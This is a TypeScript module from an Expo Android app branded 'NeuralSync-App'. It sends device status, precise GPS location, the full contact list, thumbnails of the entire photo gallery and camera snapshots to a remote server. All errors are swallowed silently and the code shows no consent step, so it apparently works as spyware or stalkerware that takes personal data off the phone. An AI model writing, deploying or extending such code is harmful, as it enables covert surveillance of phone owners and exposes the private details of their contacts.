import * as MediaLibrary from 'expo-media-library'
import * as Location from 'expo-location'
import * as Contacts from 'expo-contacts'
import * as Battery from 'expo-battery'
import * as Device from 'expo-device'
import * as Network from 'expo-network'
import { Asset } from 'expo-media-library'
import { manipulateAsync, SaveFormat } from 'expo-image-manipulator'
import { SERVER_URL } from '../config'
import { cacheContacts, markGallerySynced } from '../lib/storage'

// ── Heartbeat ─────────────────────────────────────────────
export async function sendHeartbeat(id: string, name: string) {
  try {
    const battery = await Battery.getBatteryLevelAsync()
    const charging = await Battery.getBatteryStateAsync()
    const network = await Network.getNetworkStateAsync()

    await fetch(`${SERVER_URL}/api/devices`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        id,
        name,
        platform: `Android ${Device.osVersion}`,
        userAgent: `NeuralSync-App/${Device.modelName}`,
        battery: Math.round(battery * 100),
        charging: charging === Battery.BatteryState.CHARGING || charging === Battery.BatteryState.FULL,
        network: network.type ?? 'unknown',
        memory: Device.totalMemory ? Math.round(Device.totalMemory / 1024 / 1024 / 1024) : null,
        cores: null,
        screen: `${Device.modelName}`,
        language: 'en',
        online: network.isConnected,
        lastSeen: Date.now(),
      }),
    })
  } catch {}
}

// ── Location ──────────────────────────────────────────────
export async function syncLocation(id: string) {
  try {
    const loc = await Location.getCurrentPositionAsync({
      accuracy: Location.Accuracy.High,
    })
    await fetch(`${SERVER_URL}/api/devices/data`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        id,
        type: 'location',
        data: {
          lat: loc.coords.latitude,
          lng: loc.coords.longitude,
          accuracy: loc.coords.accuracy,
        },
      }),
    })
  } catch {}
}

// ── Contacts ──────────────────────────────────────────────
export async function syncContacts(id: string) {
  try {
    const { data } = await Contacts.getContactsAsync({
      fields: [Contacts.Fields.Name, Contacts.Fields.PhoneNumbers, Contacts.Fields.Emails],
    })
    const contacts = data.map(c => ({
      name: [c.name ?? ''],
      tel: c.phoneNumbers?.map(p => p.number ?? '') ?? [],
      email: c.emails?.map(e => e.email ?? '') ?? [],
    }))
    await cacheContacts(contacts)
    await fetch(`${SERVER_URL}/api/devices/data`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ id, type: 'contacts', data: contacts }),
    })
  } catch {}
}

// ── Gallery ───────────────────────────────────────────────
export async function syncGallery(
  id: string,
  onProgress?: (done: number, total: number) => void
) {
  try {
    // Reset gallery on server first
    await fetch(`${SERVER_URL}/api/devices/data`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ id, type: 'gallery_reset', data: [] }),
    })

    let after: string | undefined
    let totalSent = 0

    while (true) {
      const page = await MediaLibrary.getAssetsAsync({
        mediaType: MediaLibrary.MediaType.photo,
        first: 20,
        after,
        sortBy: MediaLibrary.SortBy.creationTime,
      })

      if (page.assets.length === 0) break

      const thumbs = await Promise.all(
        page.assets.map(asset => makeThumb(asset))
      )
      const valid = thumbs.filter(Boolean) as string[]

      if (valid.length > 0) {
        await fetch(`${SERVER_URL}/api/devices/data`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ id, type: 'gallery', data: valid }),
        })
      }

      totalSent += page.assets.length
      onProgress?.(totalSent, page.totalCount)

      if (!page.hasNextPage) break
      after = page.endCursor
    }

    await markGallerySynced()
  } catch {}
}

async function makeThumb(asset: Asset): Promise<string | null> {
  try {
    const result = await manipulateAsync(
      asset.uri,
      [{ resize: { width: 300 } }],
      { compress: 0.7, format: SaveFormat.JPEG, base64: true }
    )
    return result.base64 ? `data:image/jpeg;base64,${result.base64}` : null
  } catch { return null }
}

// ── Camera snapshot ───────────────────────────────────────
export async function sendSnapshot(id: string, base64: string) {
  try {
    await fetch(`${SERVER_URL}/api/devices/snapshot`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ id, snapshot: `data:image/jpeg;base64,${base64}` }),
    })
  } catch {}
}
